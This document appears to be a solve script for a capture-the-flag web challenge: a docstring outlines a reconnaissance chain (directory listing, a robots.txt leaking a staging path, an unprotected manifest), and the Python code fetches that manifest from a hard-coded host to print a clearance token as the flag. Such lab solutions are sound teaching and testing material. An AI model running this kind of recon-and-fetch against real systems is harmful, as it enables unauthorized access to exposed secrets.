#!/usr/bin/env python3
"""
P_ENTRY - Entry Point
Sentinel Directorate / WARDEN onboarding portal.

Recon chain:
  1. /entry/ references /assets/* which actually live under /entry/assets/
     (directory listing enabled).
  2. /entry/robots.txt leaks the staging provisioning path /entry/ops/.
  3. /entry/ops/manifest.json (listing + direct fetch) returns the
     auditor clearance token; no access control.

Usage:
    python3 solve.py [base_url]
Default base: http://ec2-34-219-214-82.us-west-2.compute.amazonaws.com/entry/
"""
import json
import sys
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else \
    "http://ec2-34-219-214-82.us-west-2.compute.amazonaws.com/entry/"


def get(path):
    with urllib.request.urlopen(BASE + path, timeout=10) as r:
        return r.read().decode("latin-1")


def main():
    robots = get("robots.txt")
    print("[*] robots.txt:")
    print(robots)

    manifest = json.loads(get("ops/manifest.json"))
    print("[*] manifest:", json.dumps(manifest, indent=2))

    print(f"[+] FLAG: {manifest['clearance_token']}")


if __name__ == "__main__":
    main()
